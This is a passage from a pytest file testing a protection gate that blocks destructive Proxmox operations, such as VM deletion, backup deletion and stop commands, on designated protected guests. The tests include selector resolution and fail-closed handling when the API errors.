            gate, "create_backup", {"vmid": 110, "mode": "stop", "all": False}, read_only_tools=ro, target_service="PVE"
        )
    with pytest.raises(ProtectedGuestError):
        enforce_protected_guest_policy(
            gate, "execute_node_command", {"command": "qm stop 110"}, read_only_tools=ro, target_service="PVE"
        )
    enforce_protected_guest_policy(
        gate, "execute_node_command", {"command": "qm status 110"}, read_only_tools=ro, target_service="PVE"
    )
    with pytest.raises(ProtectedGuestError):
        enforce_protected_guest_policy(gate, "delete_vm", {"vmid": 110}, read_only_tools=ro, target_service="PBS")

    # Non-PVE skips dynamic API lookup.
    enforce_protected_guest_policy(gate, "delete_vm", {"vmid": 200}, read_only_tools=ro, target_service="PBS")

    # Selector resolved against cluster.resources blocks QEMU VM name not passed statically as protected_names match.
    vmid_only_gate = _gate(protected_vmids=[110])
    api_vm = _FakeProxmoxAPI(resources=[{"node": "pve1", "vmid": 110, "name": "app-vm"}])
    with pytest.raises(ProtectedGuestError):
        enforce_protected_guest_policy(
            vmid_only_gate,
            "execute_container_command",
            {"selector": "app-vm"},
            read_only_tools=ro,
            target_service="PVE",
            proxmox_api=api_vm,
        )

    # Selector matching protected name by VMID and caching cluster.resources once.
    api_cache = _FakeProxmoxAPI(resources=[{"node": "pve1", "vmid": 250, "name": "romm"}])
    with pytest.raises(ProtectedGuestError):
        enforce_protected_guest_policy(
            gate,
            "delete_vm",
            {"selector": "250", "vmid": 250},
            read_only_tools=ro,
            target_service="PVE",
            proxmox_api=api_cache,
        )
    assert api_cache.cluster.resources.calls == 1

    # Selector misses cluster.resources, then hits resolve_container_targets for LXC hostname.
    api_miss = _FakeProxmoxAPI(resources=[{"node": "pve1", "vmid": 300, "name": "other"}])
    with pytest.raises(ProtectedGuestError):
        enforce_protected_guest_policy(
            gate,
            "execute_container_command",
            {"selector": "alias-host"},
            read_only_tools=ro,
            target_service="PVE",
            proxmox_api=api_miss,
            resolve_container_targets=lambda _s: [("pve1", 110, "alias-host")],
        )
    # Non-protected resolved container allowed and populates vmid check.
    enforce_protected_guest_policy(
        gate,
        "execute_container_command",
        {"selector": "alias-safe"},
        read_only_tools=ro,
        target_service="PVE",
        proxmox_api=api_miss,
        resolve_container_targets=lambda _s: [("pve1", 300, "other"), ("pve1", "invalid", "unparsed")],
    )
    assert api_miss.cluster.resources.calls == 2

    # Selector node:vmid and node/name forms against cluster.resources (including safe non-protected pass-through).
    api_forms = _FakeProxmoxAPI(
        resources=[
            {"node": "pve1", "vmid": 110, "name": "app-vm"},
            {"node": "pve1", "vmid": 200, "name": "safe"},
            {"node": "pve1", "vmid": None, "name": "no-vmid"},
        ]
    )
    enforce_protected_guest_policy(
        vmid_only_gate,
        "delete_vm",
        {"selector": "pve1:200,no-vmid"},
        read_only_tools=ro,
        target_service="PVE",
        proxmox_api=api_forms,
    )
    with pytest.raises(ProtectedGuestError):
        enforce_protected_guest_policy(
            vmid_only_gate,
            "delete_vm",
            {"selector": "pve1:0110"},
            read_only_tools=ro,
            target_service="PVE",
            proxmox_api=api_forms,
        )
    with pytest.raises(ProtectedGuestError):
        enforce_protected_guest_policy(
            vmid_only_gate,
            "delete_vm",
            {"selector": "pve1/app-vm"},
            read_only_tools=ro,
            target_service="PVE",
            proxmox_api=api_forms,
        )

    # delete_backup queries storage content and blocks matching protected VMID or fails closed on error/non-list.
    api_backup = _FakeProxmoxAPI(
        resources=[{"node": "pve1", "vmid": 260, "name": "safe"}],
        content=[{"volid": "local:backup/unrelated.vma", "vmid": 260}, {"volid": "local:backup/opaque.vma", "vmid": 110}],
    )
    with pytest.raises(ProtectedGuestError):
        enforce_protected_guest_policy(
            gate,
            "delete_backup",
            {"node": "pve1", "storage": "local", "volid": "local:backup/opaque.vma"},
            read_only_tools=ro,
            target_service="PVE",
            proxmox_api=api_backup,
        )
    api_backup_ok = _FakeProxmoxAPI(
        resources=[{"node": "pve1", "vmid": 260, "name": "safe"}],
        content=[{"volid": "local:backup/other.vma", "vmid": 260}, {"volid": "local:backup/other.vma", "vmid": None}],
    )
    enforce_protected_guest_policy(
        gate,
        "delete_backup",
        {"node": "pve1", "storage": "local", "volid": "local:backup/other.vma"},
        read_only_tools=ro,
        target_service="PVE",
        proxmox_api=api_backup_ok,
    )
    api_backup_err = _FakeProxmoxAPI(content_exc=RuntimeError("boom"))
    with pytest.raises(ProtectedGuestError):
        enforce_protected_guest_policy(
            gate,
            "delete_backup",
            {"node": "pve1", "storage": "local", "volid": "local:backup/x.vma"},
            read_only_tools=ro,
            target_service="PVE",
            proxmox_api=api_backup_err,
        )
    api_backup_bad = _FakeProxmoxAPI(content={"unexpected": True})
    with pytest.raises(ProtectedGuestError):
        enforce_protected_guest_policy(
            gate,
            "delete_backup",
            {"node": "pve1", "storage": "local", "volid": "local:backup/x.vma"},
            read_only_tools=ro,
            target_service="PVE",
            proxmox_api=api_backup_bad,
        )

    # protected_names VMID -> name cross-check (without selector).
    api_name_hit = _FakeProxmoxAPI(resources=[{"node": "pve1", "vmid": 270, "name": "ROMM"}])
    with pytest.raises(ProtectedGuestError):
        enforce_protected_guest_policy(
            gate,
            "delete_vm",
            {"vmid": 270},
            read_only_tools=ro,
            target_service="PVE",
            proxmox_api=api_name_hit,
        )

    # cluster.resources failure or non-list fails closed.
    with pytest.raises(ProtectedGuestError):
        enforce_protected_guest_policy(
            gate,
            "delete_vm",
            {"vmid": 270},
            read_only_tools=ro,
            target_service="PVE",
            proxmox_api=_FakeProxmoxAPI(res_exc=RuntimeError("down")),
        )
    with pytest.raises(ProtectedGuestError):
        enforce_protected_guest_policy(
            gate,
            "delete_vm",
            {"vmid": 270},
            read_only_tools=ro,
            target_service="PVE",
            proxmox_api=_FakeProxmoxAPI(resources={"bad": True}),
        )

    # enforce_protected_job_policy paths.
    enforce_protected_job_policy(
        empty_gate, {"tool_name": "delete_vm", "metadata": {"vmid": 110}}, read_only_tools=ro, target_service="PVE"
    )
    enforce_protected_job_policy(
        gate, {"tool_name": "get_vms", "metadata": {"vmid": 110}}, read_only_tools=ro, target_service="PVE"
    )
    enforce_protected_job_policy(
        gate,
        {"tool_name": "create_backup", "retry_spec": {"params": {"vmid": 110, "mode": "snapshot"}}},
        read_only_tools=ro,
        target_service="PVE",
    )
    with pytest.raises(ProtectedGuestError):
        enforce_protected_job_policy(
            gate,
            {"tool_name": "delete_vm", "retry_spec": {"params": {"vmid": 110}}},
            read_only_tools=ro,
            target_service="PVE",
        )
    with pytest.raises(ProtectedGuestError):
        enforce_protected_job_policy(
            gate,
            {"tool_name": "delete_vm", "retry_spec": {"params": {"vmid": 270}}},
            read_only_tools=ro,
            target_service="PVE",
            proxmox_api=_FakeProxmoxAPI(resources=[{"node": "pve1", "vmid": 270, "name": "romm"}]),
        )
    enforce_protected_job_policy(
        gate,
        {"tool_name": "delete_vm", "retry_spec": {"params": {"vmid": 271}}},
        read_only_tools=ro,
        target_service="PVE",
        proxmox_api=_FakeProxmoxAPI(resources=[{"node": "pve1", "vmid": 271, "name": "safe"}]),
    )
